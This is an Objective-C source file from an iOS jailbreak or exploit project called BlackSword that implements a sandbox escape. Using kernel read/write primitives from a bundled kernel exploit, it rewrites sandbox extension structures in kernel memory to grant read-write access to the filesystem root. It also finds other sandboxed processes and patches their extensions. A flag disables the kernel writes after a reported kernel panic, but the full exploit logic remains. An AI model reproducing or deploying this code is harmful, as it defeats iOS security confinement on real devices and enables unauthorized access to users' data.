//
//  sandbox.m
//  BlackSword
//
//  Created by seo on 4/6/26.
//

#import <Foundation/Foundation.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <stdbool.h>
#import <stdint.h>
#import <stddef.h>
#import <dirent.h>
#import <dlfcn.h>

#import "sandbox.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"
#import "../kexploit/vnode.h"
#import "../kexploit/offsets.h"
#import "sandbox_structs.h"

// The original idea is from https://x.com/CrazyMind90/status/2040484080622465056
// Kudos to CrazyMind90 for revealing new sbx escape technique!
// This is almost same behavior with sandbox_extension_consume with r/w on root
// Confirmed works on iPhone 14 Pro/17.2.1, iPhone SE3/26.0
// Baseline 9 is the safe layout for the 17-26 matrix (18.6 is a 128-byte
// object with nine type buckets). Some 15/16/18.3 builds use sixteen; probe
// slots 9-15 for a real class node instead of selecting by OS version alone
// (18.3 is 16-slot, 18.6 is 9-slot, so a version table is not universal).
#define EXT_SET_SLOTS_BASELINE 9
#define EXT_SET_SLOTS_WIDE 16
static int gExtSetSlotCount = EXT_SET_SLOTS_BASELINE;

// fix7 (2026-12-06 run): the sandbox escape is rebuilt on lara/FFKRW's
// device-proven 16.6 mechanics (tosoonmulu123-ui/DSPloit lara/kexploit/pe/sbx.m
// + its cyanide variant by CrazyMind90/zeroxjf). On iOS 16 the PRIMARY path is
// cofi_ios16_sbx_escape() below: issue a REAL extension through libsandbox,
// transplant the app's container-extension meta into it, rewrite its path to
// "/" (the KeepSword lara copy carries this dedicated ios16 branch; the
// DSPloit copy does not). The patch/borrow machinery below is the iOS 15.x
// path and the 16.x fallback:
//   1. EVERY pointer field in the sandbox path is read with kread_ptr (XPACI).
//      The fix6 bulk struct kreadbuf reads lost PAC stripping, which is why the
//      probe found no class names on the iPhone 12 / 16.6 arm64e kernel.
//   2. The sandbox policy's per-label slot is l_perpolicy[1] on 16.x — lara
//      hardcodes OFF_LABEL_SANDBOX = 0x10 and it is proven on iPhone 12-class
//      devices. Slot probing remains only as a shape-validated fallback for
//      15.x (the policy slot is registration-order dependent there).
//   3. A freshly launched app can have ZERO live extensions, and SpringBoard
//      is unsandboxed on iOS (its slot-1 label reads 0xFFFF...FF — chain log
//      2026-12-05 17:47), so "borrow from SpringBoard" can never work. The
//      fallback walks allproc for ANY sandboxed process with a patchable
//      extension, patches ITS extension set in place, then copies its bucket
//      pointers into ours.
// Accepted candidate rule everywhere: an ext_set is trusted only when one of
// its class nodes chains to an extension whose data buffer starts with '/'
// — this keeps foreign policies' per-label data out of the write paths.

#define SANDBOX_LABEL_SLOT_MAX 16
static uint32_t gSandboxPolicySlot = UINT32_MAX;

static uint64_t sandbox_ext_set_for_slot(uint64_t label, uint32_t slot) {
    if (!label || !is_kaddr_valid(label) || slot >= SANDBOX_LABEL_SLOT_MAX)
        return 0;
    uint64_t sbx = kread_ptr(label + off_label_l_perpolicy_amfi + 8 * slot);
    if (!sbx || !is_kaddr_valid(sbx))
        return 0;
    // struct sandbox_label: profile@0x0, flags@0x8, extension_set@0x10
    uint64_t ext_set = kread_ptr(sbx + offsetof(struct sandbox_label, extension_set));
    if (!ext_set || !is_kaddr_valid(ext_set))
        return 0;
    return ext_set;
}

static bool sandbox_node_is_class(uint64_t node) {
    if (!node || !is_kaddr_valid(node) || (node & 0x1F))
        return false;

    uint64_t class_name = kread_ptr(node + 0x10);
    if (!class_name || !is_kaddr_valid(class_name))
        return false;

    char name[16] = {0};
    kreadbuf(class_name, name, sizeof(name) - 1);
    return strncmp(name, "com.apple.", 10) == 0;
}

// iOS 18.6's extension_set is a 128-byte object with nine type buckets;
// newer/older builds may carry sixteen. Probe the extra slots for a real
// class node instead of blindly treating every qword as one.
static int ext_set_slot_count(uint64_t ext_set) {
    if (!ext_set || !is_kaddr_valid(ext_set))
        return gExtSetSlotCount;

    for (int i = EXT_SET_SLOTS_BASELINE; i < EXT_SET_SLOTS_WIDE; i++) {
        if (sandbox_node_is_class(kread_ptr(ext_set + 8 * i))) {
            gExtSetSlotCount = EXT_SET_SLOTS_WIDE;
            return gExtSetSlotCount;
        }
    }
    gExtSetSlotCount = EXT_SET_SLOTS_BASELINE;
    return gExtSetSlotCount;
}

static bool ext_set_looks_patchable(uint64_t ext_set) {
    if (!ext_set || !is_kaddr_valid(ext_set))
        return false;
    int slots = ext_set_slot_count(ext_set);
    for (int i = 0; i < slots; i++) {
        uint64_t node = kread_ptr(ext_set + 8 * i);
        for (int hop = 0; hop < 8 && node && is_kaddr_valid(node); hop++) {
            if (!sandbox_node_is_class(node))
                break;
            uint64_t ext = kread_ptr(node + 0x8);
            uint64_t data = ext ? kread_ptr(ext + 0x40) : 0;
            if (data && is_kaddr_valid(data)) {
                char head_str[4] = {0};
                kreadbuf(data, head_str, sizeof(head_str) - 1);
                if (head_str[0] == '/')
                    return true;
            }
            uint64_t next = kread_ptr(node + 0x0);
            if (!next || !is_kaddr_valid(next) || next == node)
                break;
            node = next;
        }
    }
    return false;
}

static uint64_t sandbox_resolve_ext_set(uint64_t label) {
    if (!label || !is_kaddr_valid(label))
        return 0;
    bool ios16plus = SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"16.0");

    // Slot 1 first. Unconditional on 16.x (lara's device proof); on 15.x it
    // must also pass the shape check because the slot order is unproven there.
    if (gSandboxPolicySlot == UINT32_MAX || gSandboxPolicySlot == 1) {
        uint64_t es = sandbox_ext_set_for_slot(label, 1);
        if (es && (ios16plus || ext_set_looks_patchable(es))) {
            if (gSandboxPolicySlot != 1)
                printf("[sandbox] live policy slot: 1 ext_set=%#llx\n", es);
            gSandboxPolicySlot = 1;
            return es;
        }
    }

    if (gSandboxPolicySlot != UINT32_MAX && gSandboxPolicySlot != 1) {
        uint64_t es = sandbox_ext_set_for_slot(label, gSandboxPolicySlot);
        if (es)
            return es;
    }

    for (uint32_t slot = 0; slot < SANDBOX_LABEL_SLOT_MAX; slot++) {
        if (slot == 1) continue;
        uint64_t es = sandbox_ext_set_for_slot(label, slot);
        if (es && ext_set_looks_patchable(es)) {
            printf("[sandbox] live policy slot: %u ext_set=%#llx\n", slot, es);
            gSandboxPolicySlot = slot;
            return es;
        }
    }
    return 0;
}

static uint32_t sandbox_patch_slot(void) {
    return (gSandboxPolicySlot != UINT32_MAX) ? gSandboxPolicySlot : 1;
}

// Patch every '/'-path extension of one extension set to "/" + read-write
// class (lara sbx_escape patchext + cyanide's consumed/issued/st_dev/st_ino),
// then fill empty hash slots with the patched exemplar node.
static int sandbox_patch_ext_set(uint64_t ext_set_kptr) {
    if (!ext_set_kptr || !is_kaddr_valid(ext_set_kptr))
        return -1;

    int patched = 0;
    uint64_t exemplar = 0;
    int slots = ext_set_slot_count(ext_set_kptr);

    for (int i = 0; i < slots; i++) {
        uint64_t node = kread_ptr(ext_set_kptr + 8 * i);
        for (int hop = 0; hop < 64 && node && is_kaddr_valid(node); hop++) {
            // Never treat an interior pointer (for example a 9-bucket set's
            // slot 13 reading a lock field) as a class node: writing 0x20
            // bytes there overflows the 128-byte zone element on 18.6.
            if (!sandbox_node_is_class(node))
                break;

            uint64_t ext = kread_ptr(node + 0x8);
            uint64_t path_buf = ext ? kread_ptr(ext + 0x40) : 0;
            uint64_t path_len = ext ? kread64(ext + 0x48) : 0;
            if (path_buf && is_kaddr_valid(path_buf) && path_len > 0) {
                char cur[0x20] = {0};
                kreadbuf(path_buf, cur, sizeof(cur) - 1);
                if (cur[0] == '/') {
                    uint8_t root_path[] = { '/', '\0' };
                    kwrite_zone_field(path_buf, root_path, sizeof(root_path));

                    const char *new_class = "com.apple.app-sandbox.read-write";
                    kwrite_zone_field(path_buf + 0x20, new_class,
                                      strlen(new_class) + 1);
                    uint8_t zero[0x20] = {0};
                    kwrite_zone_field(path_buf + 0x40, zero, sizeof(zero));

                    // node.class_name = path_buf + 0x20 (lara setrwclass layout)
                    uint8_t cn_buf[0x20];
                    kreadbuf(node, cn_buf, sizeof(cn_buf));
                    *(uint64_t *)(cn_buf + 0x10) = path_buf + 0x20;
                    kwrite_zone_element(node, cn_buf, sizeof(cn_buf));

                    uint64_t path_len_one = 1;
                    uint8_t consumed = 1;
                    uint8_t storage_class = SC_ISSUED;
                    kwrite_zone_field(ext + 0x48, &path_len_one,
                                      sizeof(path_len_one));
                    kwrite_zone_field(ext + 0x50, &consumed, sizeof(consumed));
                    kwrite_zone_field(ext + 0x51, &storage_class,
                                      sizeof(storage_class));

                    struct stat st;
                    stat("/", &st);
                    uint32_t st_dev = (uint32_t)st.st_dev;
                    uint64_t st_ino = (uint64_t)st.st_ino;
                    kwrite_zone_field(ext + 0x54, &st_dev, sizeof(st_dev));
                    kwrite_zone_field(ext + 0x58, &st_ino, sizeof(st_ino));

                    exemplar = node;
                    patched++;
                }
            }
            uint64_t next = kread_ptr(node + 0x0);
            if (!next || !is_kaddr_valid(next) || next == node)
                break;
            node = next;
        }
    }

    if (patched && exemplar) {
        for (int i = 0; i < slots; i++) {
            uint64_t h = kread_ptr(ext_set_kptr + 8 * i);
            if (!h || !is_kaddr_valid(h))
                kwrite_zone_field(ext_set_kptr + 8 * i, &exemplar,
                                  sizeof(exemplar));
        }
    }

    printf("[sandbox] patched %d extension(s) in ext_set=%#llx\n", patched, ext_set_kptr);
    return patched ? 0 : -1;
}

static void sandbox_copy_ext_set(uint64_t from_kptr, uint64_t to_kptr) {
    int slots = ext_set_slot_count(from_kptr);
    for (int i = 0; i < slots; i++) {
        uint64_t what = kread_ptr(from_kptr + 8 * i);
        kwrite_zone_field(to_kptr + 8 * i, &what, sizeof(what));
    }
}

// Walk allproc for a sandboxed victim whose ext_set carries a patchable
// extension. Unsandboxed processes (launchd, SpringBoard) are skipped
// automatically: their label slot reads 0xFFFF...FF or no ext_set at all.
static uint64_t sandbox_find_victim_ext_set(uint64_t self_proc) {
    if (!g_kutils_allproc_base_offset || !g_kernel_base)
        return 0;
    uint64_t head = g_kernel_base + g_kutils_allproc_base_offset;
    uint64_t proc = kread_ptr(head);
    for (int i = 0; i < 512 && proc && is_kaddr_valid(proc); i++) {
        if (self_proc && proc == self_proc) {
            proc = kread_ptr(proc + off_proc_p_list_le_next);
            continue;
        }
        uint64_t label = proc_get_cred_label(proc);
        if (label && is_kaddr_valid(label)) {
            uint64_t es = sandbox_ext_set_for_slot(label, sandbox_patch_slot());
            if (!es && gSandboxPolicySlot == UINT32_MAX) {
                for (uint32_t slot = 0; slot < SANDBOX_LABEL_SLOT_MAX && !es; slot++)
                    es = sandbox_ext_set_for_slot(label, slot);
            }
            if (es && ext_set_looks_patchable(es)) {
                printf("[sandbox] victim proc=%#llx ext_set=%#llx\n", proc, es);
                return es;
            }
        }
        uint64_t next = kread_ptr(proc + off_proc_p_list_le_next);
        if (!next || !is_kaddr_valid(next) || next == proc)
            break;
        proc = next;
    }
    return 0;
}

int check_sandbox_var_rw(void) {
    pid_t pid = getpid();
    int r = sandbox_check(pid, "file-read-data",  SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    int w = sandbox_check(pid, "file-write-data", SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    return (r == 0 && w == 0) ? 0 : -1;
}

// ---- iOS 16 dedicated escape (donor: KeepSword lara ios16_sbx_escape) ----
// Instead of fabricating extension fields, the app ISSUES a real extension for
// a path inside its own container through libsandbox (any app may do this),
// consumes it, then transplants the container extension's +0x50 meta pointer
// into the probe extension and rewrites its path to "/". The kernel set up
// every other field itself, so the forged pair is internally consistent.
// iOS 16 differences vs 17/18: ext table pointer at sbx+0x08 (then +0x10),
// 18 hash buckets, per-class extension LISTS (ext.next@0x0, handle@0x8),
// ext meta pointer at +0x50 (not consumed/issued bytes).
#define IOS16_OFF_SANDBOX_EXT_TABLE 0x08
#define IOS16_OFF_EXT_META          0x50
#define IOS16_BUCKET_COUNT          18
#define IOS16_TARGET_PATH           "/"

extern int64_t sandbox_extension_consume(const char *extension_token);

static bool cofi_class_name_is(uint64_t class_ptr, const char *expected) {
    if (!class_ptr || !is_kaddr_valid(class_ptr) || !expected)
        return false;
    size_t len = strlen(expected);
    if (len > 32) len = 32;
    char got[33] = {0};
    for (size_t off = 0; off < len; off += 8) {
        uint64_t q = kread64(class_ptr + off);
        size_t n = len - off;
        if (n > 8) n = 8;
        memcpy(got + off, &q, n);
    }
    return memcmp(got, expected, len) == 0;
}

static bool cofi_class_name_known(uint64_t class_ptr) {
    return cofi_class_name_is(class_ptr, "com.apple.sandbox.container") ||
           cofi_class_name_is(class_ptr, "com.apple.sandbox.executable") ||
           cofi_class_name_is(class_ptr, "com.apple.app-sandbox.read") ||
           cofi_class_name_is(class_ptr, "com.apple.app-sandbox.read-write") ||
           cofi_class_name_is(class_ptr, "com.apple.app-sandbox.write");
}

static bool cofi_ios16_table_valid(uint64_t table) {
    if (!table || !is_kaddr_valid(table))
        return false;
    for (int bucket = 0; bucket < IOS16_BUCKET_COUNT; bucket++) {
        uint64_t node = kread_ptr(table + (uint64_t)bucket * 8);
        for (int depth = 0; depth < 8 && node && is_kaddr_valid(node); depth++) {
            uint64_t next_node = kread_ptr(node + 0x00);
            uint64_t ext = kread_ptr(node + 0x08);
            uint64_t class_ptr = kread_ptr(node + 0x10);
            if (cofi_class_name_known(class_ptr) && ext && is_kaddr_valid(ext)) {
                uint64_t path = kread_ptr(ext + 0x40);
                uint64_t len = kread64(ext + 0x48);
                if (path && is_kaddr_valid(path) && len > 0 && len < 0x400) {
                    return true;
                }
            }
            if (!next_node || next_node == node)
                break;
            node = next_node;
        }
    }
    return false;
}

static uint64_t cofi_ios16_ext_table(uint64_t sbx) {
    uint64_t table = kread_ptr(sbx + IOS16_OFF_SANDBOX_EXT_TABLE);
    if (cofi_ios16_table_valid(table))
        return table;
    table = kread_ptr(sbx + 0x10);
    if (cofi_ios16_table_valid(table))
        return table;
    return 0;
}

static int64_t cofi_seed_probe(void) {
    @autoreleasepool {
        NSArray<NSString *> *dirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        NSString *docs = dirs.firstObject ?: NSHomeDirectory();
        NSString *probe = [docs stringByAppendingPathComponent:@"cofi-sbx-probe"];
        if (probe.length == 0)
            return -1;
        [[NSFileManager defaultManager] createDirectoryAtPath:probe
                                  withIntermediateDirectories:YES
                                                   attributes:nil
                                                        error:nil];

        void *h = dlopen("libsandbox.dylib", RTLD_NOW);
        if (!h)
            h = dlopen("/usr/lib/libsandbox.dylib", RTLD_NOW);
        if (!h)
            return -1;
        typedef char *(*issue_to_self_t)(const char *, const char *, int);
        typedef char *(*issue_file_t)(const char *, const char *, int);
        typedef void (*free_token_t)(char *);
        issue_to_self_t issue_to_self = (issue_to_self_t)dlsym(h, "sandbox_extension_issue_file_to_self");
        issue_file_t issue_file = (issue_file_t)dlsym(h, "sandbox_extension_issue_file");
        free_token_t free_token = (free_token_t)dlsym(h, "sandbox_extension_free");
        if (!issue_to_self && !issue_file)
            return -1;

        const char *classes[] = {
            "com.apple.app-sandbox.read-write",
            "com.apple.app-sandbox.read",
            "com.apple.app-sandbox.write",
        };
        const char *cpath = probe.fileSystemRepresentation;
        for (size_t i = 0; i < sizeof(classes) / sizeof(classes[0]); i++) {
            char *token = NULL;
            if (issue_to_self)
                token = issue_to_self(classes[i], cpath, 0);
            if (!token && issue_file)
                token = issue_file(classes[i], cpath, 0);
            if (!token)
                continue;
            int64_t handle = sandbox_extension_consume(token);
            if (free_token)
                free_token(token);
            else
                free(token);
            if (handle >= 0)
                return handle;
        }
        return -1;
    }
}

// 18 buckets; each class node chains a LIST of extensions (ext.next@0x0).
static bool cofi_ios16_find_ext(uint64_t table, const char *class_name,
                                int64_t handle, bool any_handle, uint64_t *out_ext) {
    if (out_ext)
        *out_ext = 0;
    if (!table || !is_kaddr_valid(table))
        return false;
    for (int bucket = 0; bucket < IOS16_BUCKET_COUNT; bucket++) {
        uint64_t node = kread_ptr(table + (uint64_t)bucket * 8);
        for (int node_depth = 0; node_depth < 8 && node && is_kaddr_valid(node); node_depth++) {
            uint64_t next_node = kread_ptr(node + 0x00);
            uint64_t ext = kread_ptr(node + 0x08);
            uint64_t class_ptr = kread_ptr(node + 0x10);
            if (cofi_class_name_is(class_ptr, class_name)) {
                for (int ext_depth = 0; ext_depth < 8 && ext && is_kaddr_valid(ext); ext_depth++) {
                    uint64_t next_ext = kread_ptr(ext + 0x00);
                    int64_t ext_handle = (int64_t)kread64(ext + 0x08);
                    if (any_handle || ext_handle == handle) {
                        if (out_ext)
                            *out_ext = ext;
                        return true;
                    }
                    if (!next_ext || next_ext == ext)
                        break;
                    ext = next_ext;
                }
            }
            if (!next_node || next_node == node)
                break;
            node = next_node;
        }
    }
    return false;
}

static bool cofi_write64_in_block(uint64_t addr, uint64_t value) {
    uint64_t base = addr & ~(uint64_t)(0x20 - 1);
    uint64_t off = addr - base;
    if (off + sizeof(uint64_t) > 0x20)
        return false;
    uint8_t buf[0x20];
    kreadbuf(base, buf, sizeof(buf));
    *(uint64_t *)(buf + off) = value;
    kwrite_zone_element(base, buf, sizeof(buf));
    return true;
}

static bool cofi_set_ext_path(uint64_t ext, const char *target) {
    uint64_t path = kread_ptr(ext + 0x40);
    if (!path || !is_kaddr_valid(path) || !target)
        return false;

    uint64_t target_len = (uint64_t)strlen(target);
    uint64_t first = path & ~(uint64_t)(0x20 - 1);
    uint64_t end = path + target_len + 1;
    if (!is_kaddr_valid(first))
        return false;
    for (uint64_t base = first; base < end; base += 0x20) {
        uint8_t block[0x20];
        kreadbuf(base, block, sizeof(block));
        for (uint64_t addr = base; addr < base + 0x20; addr++) {
            if (addr < path || addr >= end)
                continue;
            uint64_t idx = addr - path;
            block[addr - base] = (idx < target_len) ? (uint8_t)target[idx] : 0;
        }
        kwrite_zone_element(base, block, sizeof(block));
    }

    bool wrote_len = cofi_write64_in_block(ext + 0x48, target_len);
    uint64_t check_path = kread_ptr(ext + 0x40);
    char got[8] = {0};
    if (wrote_len && check_path && is_kaddr_valid(check_path)) {
        kreadbuf(check_path, got, sizeof(got) - 1);
    }
    return wrote_len && kread64(ext + 0x48) == target_len &&
           (target_len <= 7 ? memcmp(got, target, target_len) == 0 : true);
}

static bool cofi_test_root_access(void) {
    DIR *dir = opendir(IOS16_TARGET_PATH);
    if (dir)
        closedir(dir);
    int fd = open("/private/var/mobile/Library/Preferences/cofi-sbx-access.txt", O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0)
        return false;
    const char marker[] = "cofi-sbx-test\n";
    ssize_t written = write(fd, marker, sizeof(marker) - 1);
    close(fd);
    int unlinked = unlink("/private/var/mobile/Library/Preferences/cofi-sbx-access.txt");
    return dir != NULL && written == (ssize_t)(sizeof(marker) - 1) && unlinked == 0;
}

static int cofi_ios16_sbx_escape(uint64_t label) {
    uint64_t sbx = kread_ptr(label + 0x10);
    if (!sbx || !is_kaddr_valid(sbx)) {
        printf("[sandbox/iOS16] invalid sandbox label slot-1\n");
        return -1;
    }

    int64_t probe_handle = cofi_seed_probe();
    if (probe_handle < 0) {
        printf("[sandbox/iOS16] could not issue a probe extension\n");
        return -1;
    }

    uint64_t table = cofi_ios16_ext_table(sbx);
    if (!table) {
        printf("[sandbox/iOS16] no valid extension table under sbx=%#llx\n", sbx);
        return -1;
    }

    uint64_t probe_ext = 0;
    uint64_t container_ext = 0;
    if (!cofi_ios16_find_ext(table, "com.apple.app-sandbox.read-write", probe_handle, false, &probe_ext) ||
        !probe_ext) {
        printf("[sandbox/iOS16] probe extension (handle=%lld) not found\n", probe_handle);
        return -1;
    }
    if (!cofi_ios16_find_ext(table, "com.apple.sandbox.container", 0, true, &container_ext) ||
        !container_ext) {
        printf("[sandbox/iOS16] container extension not found\n");
        return -1;
    }

    if (!cofi_write64_in_block(probe_ext + 0x48, 1))
        return -1;

    uint64_t container_meta = kread64(container_ext + IOS16_OFF_EXT_META);
    if (!cofi_write64_in_block(probe_ext + IOS16_OFF_EXT_META, container_meta))
        return -1;

    if (!cofi_set_ext_path(probe_ext, IOS16_TARGET_PATH))
        return -1;

    if (!cofi_test_root_access()) {
        printf("[sandbox/iOS16] patches applied but root access test failed\n");
        return -1;
    }

    printf("[sandbox/iOS16] escape succeeded (probe=%#llx container=%#llx meta=%#llx)\n",
           probe_ext, container_ext, container_meta);
    return 0;
}
static uint64_t sandbox_self_label(void) {
    uint64_t label = proc_get_cred_label(proc_self());
    if (!label) {
        // iOS 15/16 bootstrap: our cred hangs off the rw socket (so_cred) —
        // no proc_self/allproc needed at this stage of the chain.
        uint64_t cred = kutils_cred_for_sandbox_bootstrap();
        if (cred) {
            label = kread_ptr(cred + off_ucred_cr_label);
            printf("[sandbox] socket-cred bootstrap: cred=%#llx label=%#llx\n", cred, label);
        }
    }
    return label;
}

static bool sandbox_unsandboxed_fastpath(void) {
    // fix9b: when installed via TrollStore with our entitlements (no-container /
    // platform-application) the process is not confined at all — a successful
    // write-test under /var/mobile proves it. Skip all label/ext_set surgery in
    // that case (an entitlement-installed process still has a cr_label, but its
    // sandbox slot is empty, which the label-surgery paths would misread as
    // failure).
    const char *probe = "/var/mobile/.cofi_sbx_probe";
    errno = 0;
    int pfd = open(probe, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (pfd >= 0) {
        close(pfd);
        unlink(probe);
        printf("[sandbox] unsandboxed fast-path: plain write to %s succeeded — no patch needed\n", probe);
        return true;
    }
    return false;
}

// fix244: every write this module used to make (ext_set surgery, container meta
// transplant, hash-bucket fill, path rewrite) targets sandbox.kext structures
// whose layout we only guessed. On 20G75 a wrong guess corrupted a kalloc.32
// bucket with a proc pointer and the kernel panicked in zfree (proc_task[23]).
// The kernel-rw transport, the ESP and the provider never need file access, so
// the surgery is off: only the entitlement fast-path is still honoured.
static const bool kSandboxSurgeryEnabled = false;

int patch_sandbox_ext(void) {
    if (sandbox_unsandboxed_fastpath())
        return 0;
    if (!kSandboxSurgeryEnabled) {
        printf("[sandbox] surgery disabled (fix244): no kernel writes, "
               "continuing without file access\n");
        return -1;
    }

    uint64_t proc = proc_self();
    uint64_t label = proc ? proc_get_cred_label(proc) : 0;
    if (!label)
        label = sandbox_self_label();
    if (!label || !is_kaddr_valid(label)) {
        printf("[sandbox] no usable label: proc=%#llx label=%#llx\n", proc, label);
        return -1;
    }

    // iOS 16 primary path: issue a real extension via libsandbox, transplant
    // the container meta, rewrite the path to "/" (KeepSword lara, 16-proven).
    if (SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"16.0") && SYSTEM_VERSION_LESS_THAN(@"17.0")) {
        if (cofi_ios16_sbx_escape(label) == 0) {
            if (check_sandbox_var_rw() != 0)
                printf("[sandbox/iOS16] kernel path ok but sandbox_check denies (continuing)\n");
            return 0;
        }
        printf("[sandbox/iOS16] dedicated path failed, falling back to ext patch/borrow\n");
    }

    uint64_t self_ext_set = sandbox_resolve_ext_set(label);
    if (!self_ext_set) {
        printf("[sandbox] no l_perpolicy slot yielded a usable ext set (label=%#llx)\n", label);
        return -1;
    }

    if (sandbox_patch_ext_set(self_ext_set) == 0) {
        if (check_sandbox_var_rw() != 0)
            printf("[sandbox] kernel patches applied but sandbox_check still denies (continuing)\n");
        return 0;
    }

    // Our ext_set may be empty (fresh app launch with no issued extensions):
    // patch a sandboxed victim's set in place, then borrow its buckets.
    uint64_t victim_ext_set = sandbox_find_victim_ext_set(proc);
    if (!victim_ext_set) {
        printf("[sandbox] no sandboxed victim with patchable extensions found\n");
        return -1;
    }
    if (sandbox_patch_ext_set(victim_ext_set) != 0)
        return -1;
    sandbox_copy_ext_set(victim_ext_set, self_ext_set);
    if (check_sandbox_var_rw() != 0)
        printf("[sandbox] borrowed+patched but sandbox_check still denies (continuing)\n");
    return 0;
}

// Kept for the ESP flow: borrow extensions for our (possibly empty) ext_set.
// The named process is tried first when it is actually sandboxed; otherwise
// the allproc victim search takes over (SpringBoard is unsandboxed on iOS and
// is never a usable donor).
int borrow_sandbox_ext(const char* process) {
    if (!kSandboxSurgeryEnabled) {
        printf("[sandbox] borrow disabled (fix244): %s\n", process ? process : "?");
        return -1;
    }
    uint64_t label = sandbox_self_label();
    if (!label || !is_kaddr_valid(label)) {
        printf("borrow_sandbox_ext: no usable self label\n");
        return -1;
    }
    uint64_t self_ext_set_kptr = sandbox_resolve_ext_set(label);
    if (!self_ext_set_kptr) {
        printf("borrow_sandbox_ext: no self ext set (label=0x%llx)\n", label);
        return -1;
    }
    if (ext_set_looks_patchable(self_ext_set_kptr)) {
        printf("borrow_sandbox_ext: self ext_set=%#llx already patchable\n", self_ext_set_kptr);
        return -1;
    }

    uint64_t victim_ext_set = 0;
    if (process) {
        uint64_t victim_proc = proc_find_by_name(process);
        if (victim_proc && victim_proc != (uint64_t)-1 && is_kaddr_valid(victim_proc)) {
            uint64_t victim_label = proc_get_cred_label(victim_proc);
            if (victim_label && is_kaddr_valid(victim_label)) {
                victim_ext_set = sandbox_ext_set_for_slot(victim_label, sandbox_patch_slot());
                if (victim_ext_set && !ext_set_looks_patchable(victim_ext_set))
                    victim_ext_set = 0;
            }
        }
        if (!victim_ext_set)
            printf("borrow_sandbox_ext: %s has no usable ext set (unsandboxed?)\n", process);
    }
    if (!victim_ext_set)
        victim_ext_set = sandbox_find_victim_ext_set(proc_self());
    if (!victim_ext_set) {
        printf("borrow_sandbox_ext: no sandboxed victim found\n");
        return -1;
    }

    if (sandbox_patch_ext_set(victim_ext_set) != 0)
        return -1;
    sandbox_copy_ext_set(victim_ext_set, self_ext_set_kptr);
    printf("borrow_sandbox_ext: borrowed+patched ext_set=%#llx -> self=%#llx\n",
           victim_ext_set, self_ext_set_kptr);
    return 0;
}
